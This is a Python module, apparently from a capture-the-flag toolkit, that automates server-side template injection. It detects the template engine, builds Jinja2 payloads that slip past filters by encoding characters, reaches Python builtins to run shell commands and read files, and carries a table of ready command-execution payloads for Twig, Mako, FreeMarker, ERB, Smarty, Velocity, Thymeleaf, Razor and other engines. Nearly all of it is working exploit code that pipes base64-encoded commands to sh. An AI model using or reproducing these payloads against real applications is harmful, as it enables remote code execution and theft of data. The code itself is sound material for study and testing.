"""Template injection: finds the engine, writes a payload that passes the filter, gives a shell.

    s = requests.Session()
    t = ssti(lambda p: s.post(url, data={"text": p}).text)     # function(payload) -> the page that comes back
    print(t.engine, t.payload); print(t.sh("ls -la; cat flag*"))"""
import base64
import html
import re

from .jail import Pieces, Stuck

A, Z = "zq", "qz"                                             # around everything, to find it again in the page


def between(page):
    for text in (page, html.unescape(page)):
        m = re.search(A + r"(.*?)" + Z, text, re.S)
        if m:
            return html.unescape(m.group(1))
    return None


class Jinja(Pieces):
    engine = "Jinja2"

    def __init__(self, send, ok=None, show=print):
        super().__init__()
        self.send, self.show, self.payload = send, show or (lambda *a: None), ""
        echo = between(str(send(A + "abc" + Z))) == "abc"
        if ok:
            self.allowed = ok
        elif echo:                                            # plain text comes back as it is, unless the filter minds it
            self.allowed = lambda s: between(str(send(A + s + Z))) == html.unescape(s)
        else:
            refused = str(send("{{"))
            self.allowed = lambda s: str(send(s)) != refused
        self.marks = echo
        self.wrap = None
        for a, z in (("{{", "}}"), ("{%print ", "%}"), ("{%print(", ")%}"), ("{%-print(", ")-%}"), ("{{-", "-}}"), ("{%\nprint(", ")\n%}")):
            for test, want in (("7*191", "1337"), ("()", "()"), ("[]", "[]"), ("{}", "{}")):
                if want == self.value(a + test + z):
                    self.wrap = (a, z)
                    break
            if self.wrap:
                break
        if not self.wrap:
            raise Stuck("no {{ }} and no {% print %} gets through")

    def value(self, template):
        page = str(self.send(A + template + Z))
        got = between(page)
        return got if got is not None else None if self.marks else html.unescape(page)

    # -- building blocks
    @staticmethod
    def _in(o):
        return f"({o})" if re.search(r"[|~%]", o) and not (o[0] == "(" and o[-1] == ")" and o.count("(") == 1) else o

    def num(self, n):
        return self.once(("num", n), lambda: [str(n), lambda: f"(dict({'a' * n}=x)|join|length)" if n else "(x|length)", lambda: f"('{'a' * n}'|length)"])

    def attr(self, o, name):
        return self.pick([f"{self._in(o)}.{name}", lambda: f"{o}|attr({self.text(name)})", lambda: f"{self._in(o)}[{self.text(name)}]"])

    def item(self, o, key):
        return self.pick([f"{self._in(o)}.{key}" if key.isidentifier() else None, lambda: f"{self._in(o)}[{self.text(key)}]",
                          lambda: f"{self.attr(o, '__getitem__')}({self.text(key)})", lambda: f"{self.attr(o, 'get')}({self.text(key)})"])

    def text(self, s):
        safe = s.isprintable() and "\\" not in s

        def parts(q):
            return lambda: self.split(s, lambda p: self.pick([f"{q}{p}{q}"]), "~")

        def names():
            if not re.fullmatch(r"[A-Za-z_]\w*", s):
                raise Stuck

            def one(p):
                if not p.isidentifier():
                    raise Stuck
                return self.pick([f"dict({p}=x)|join"])
            return self.split(s, one, "~")

        def letters():                                        # any letter from its number: "%c" without writing it down
            pc = self.pick(["'%c'", '"%c"', "({}|string|urlencode|first~dict(c=x)|join)", "({}|escape|urlencode|first~dict(c=x)|join)"])
            return "~".join(self.pick([lambda c=c: f"{pc}|format({self.num(ord(c))})", lambda c=c: f"({pc}%{self.num(ord(c))})"]) for c in s)
        return self.once(("text", s), lambda: [
            *(f"{q}{s}{q}" for q in "'\"" if safe and q not in s),
            *(f"{q}{s.upper()}{q}|lower" for q in "'\"" if safe and q not in s and s == s.lower() and re.search("[a-z]", s)),
            *(parts(q) for q in "'\"" if safe and q not in s and len(s) < 80),
            *(lambda q=q: q + "".join(f"\\x{ord(c):02x}" if not self.ok(c) or not c.isalnum() else c for c in s) + q for q in "'\"" if s.isascii()),
            *(lambda q=q: q + "".join(f"\\x{b:02x}" for b in s.encode()) + q for q in "'\"" if s.isascii()),
            *(lambda q=q: q + "".join(f"\\{b:03o}" for b in s.encode()) + q for q in "'\"" if s.isascii()),
            *(lambda q=q: q + "".join(f"\\u{ord(c):04x}" for c in s) + q for q in "'\"" if s.isascii()),
            names, letters])

    def builtins(self):
        if "builtins" in self.memo:
            return self.memo["builtins"]
        for root in ("lipsum", "url_for", "get_flashed_messages", "cycler.", "joiner.", "namespace.", "x.", "self.", "request.", "config.", "g."):
            try:
                o = root.rstrip(".")
                if not self.ok(o):
                    continue
                if root.endswith("."):
                    o = self.attr(o, "__init__")
                glob = self.attr(o, "__globals__")
                expr = self.item(glob, "__builtins__")
                got = self.value(self.wrap[0] + self.item(expr, "len") + self.wrap[1]) or ""
                if "function len" in got:
                    self.show(f"builtins reached through {expr}")
                    self.memo["builtins"] = expr
                    return expr
            except Stuck:
                continue
        raise Stuck("no way to Python's builtins passes the filter (or the template runs in Jinja's sandbox)")

    # -- use
    def _try(self, makers):
        for make in makers:
            try:
                line = self.wrap[0] + make() + self.wrap[1]
            except Stuck:
                continue
            got = self.value(line)
            if got is not None:
                self.payload = line
                return got
        raise Stuck("no form of this passes the filter")

    def sh(self, cmd):
        code = f"__import__('os').popen({cmd!r}).read()"

        def steps():
            o = self.attr(f"{self.item(self.builtins(), '__import__')}({self.text('os')})", "popen")
            return self.attr(f"{o}({self.text(cmd)})", "read") + "()"
        return self._try([steps, lambda: f"{self.item(self.builtins(), 'eval')}({self.text(code)})"])

    def read(self, path):
        def steps():
            return self.attr(f"{self.item(self.builtins(), 'open')}({self.text(path)})", "read") + "()"
        return self._try([steps, lambda: f"{self.item(self.builtins(), 'eval')}({self.text(f'open({path!r}).read()')})"])

    def solve(self):
        return find_flag(self)


# The other engines: what shows that they work out expressions, and payloads that run a command (CMD holds no quotes)
JS = "process.mainModule.require('child_process').execSync('CMD')"
OTHERS = (
    ("{{7*191}}", (("Twig", "{{['CMD']|filter('system')|join}}"), ("Twig", "{{['CMD']|map('system')|join}}"), ("Twig", "{{['CMD','']|sort('system')|join}}"),
                   ("Twig 1", "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('CMD')}}"),
                   ("Nunjucks", "{{range.constructor(\"return global." + JS + ".toString()\")()}}"),
                   ("Tornado", "{{__import__('os').popen('CMD').read()}}"), ("Jinja-like", "{{lipsum.__globals__['os'].popen('CMD').read()}}"))),
    ("${7*191}", (("Mako", "${__import__('os').popen('CMD').read()}"), ("Mako", "${self.module.cache.util.os.popen('CMD').read()}"),
                  ("FreeMarker", "${'freemarker.template.utility.Execute'?new()('CMD')}"),
                  ("Spring EL", "${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('CMD').getInputStream()).useDelimiter('\\\\A').next()}"),
                  ("Groovy", "${'CMD'.execute().text}"), ("JavaScript", "${" + JS + "}"), ("JavaScript", "${require('child_process').execSync('CMD')}"))),
    ("<%= 7*191 %>", (("ERB", "<%= `CMD` %>"), ("ERB", "<%= IO.popen('CMD').read %>"), ("EJS", "<%= " + JS + " %>"), ("EJS", "<%= global." + JS + " %>"),
                      ("Underscore", "<%= global." + JS + " %>"))),
    ("#{7*191}", (("Pug", "#{global." + JS + "}"), ("Ruby", "#{`CMD`}"), ("Scala or EL", "#{T(java.lang.Runtime).getRuntime().exec('CMD')}"))),
    ("{7*191}", (("Smarty", "{system('CMD')}"), ("Smarty", "{if system('CMD')}{/if}"), ("Latte", "{=system('CMD')}"), ("Smarty", "{php}system('CMD');{/php}"))),
    ("#set($x=7*191)$x", (("Velocity", "#set($r=$class.inspect('java.lang.Runtime').type.getRuntime().exec('CMD'))$r.waitFor()"),)),
    ("*{7*191}", (("Thymeleaf", "*{new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('CMD').getInputStream()).useDelimiter('\\\\A').next()}"),)),
    ("@(7*191)", (("Razor", "@System.Diagnostics.Process.Start('sh','-c CMD')"),)),
)


class Other:
    """An engine that takes one fixed form; the command travels as base64, so quotes and spaces in it do not matter."""

    def __init__(self, send, engine, form, show):
        self.send, self.engine, self.form, self.show, self.payload = send, engine, form, show, ""

    def sh(self, cmd):
        code = base64.b64encode(f"echo {A}; ({cmd}) 2>&1; echo {Z}".encode()).decode()
        self.payload = self.form.replace("CMD", cmd if re.fullmatch(r"[\w ./*-]+", cmd) else f"echo {code}|base64 -d|sh")
        got = between(str(self.send(self.form.replace("CMD", f"echo {code}|base64 -d|sh"))))
        if got is None:
            raise Stuck("no output")
        return got.strip("\n") + "\n"

    def read(self, path):
        return self.sh(f"cat {path}")

    def solve(self):
        return find_flag(self)


def find_flag(t):
    out = []
    for cmd in ("cat flag* /flag* 2>/dev/null; ls", "cat $(find / -name '*flag*' -type f -size -9 -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -5); env | grep -i flag"):
        try:
            out.append(t.sh(cmd))
            if "{" in out[-1]:
                break
        except Stuck:
            break
    if not "".join(out).strip():
        for path in ("flag.txt", "/flag.txt", "flag", "/flag", "../flag.txt"):
            try:
                out.append(t.read(path))
                if out[-1].strip():
                    break
            except Stuck:
                continue
    return "\n".join(x for x in out if x.strip())


def template_signs(send):
    """Which of the expression forms the page works out."""
    return [probe for probe, _ in OTHERS if "1337" in str(send(A + probe + Z)) and "1337" not in str(send(A + probe.replace("7*191", "7+191") + Z))]


def ssti(send, ok=None, show=print):
    """Jinja2 with any filter, or another engine in its usual form: .engine, .sh(command), .read(path), .solve(), .payload.
    Stuck when nothing is worked out. ok: function(text) -> bool when the filter is known."""
    show = show or (lambda *a: None)
    try:
        j = Jinja(send, ok, show)
        twice = j.value(j.wrap[0] + "7*'7'" + j.wrap[1])
        if twice in (None, "7777777") or twice and "7777777" in twice or not j.ok("'"):
            j.sh("echo 1")
            show(f"Jinja2; {j.payload}")
            return j
    except Stuck as e:
        show(f"not Jinja2, or not this way: {e}")
    for probe, forms in OTHERS:
        if "1337" in str(send(A + probe + Z)) or probe == "{{7*191}}":
            for engine, form in forms:
                o = Other(send, engine, form, show)
                try:
                    if "1337" in o.sh("echo $((7*191))"):
                        show(f"{engine}; {form}")
                        return o
                except Stuck:
                    continue
            if probe != "{{7*191}}":
                show(f"{probe} is worked out, but none of the usual payloads runs a command")
    raise Stuck("no template expression is worked out here")
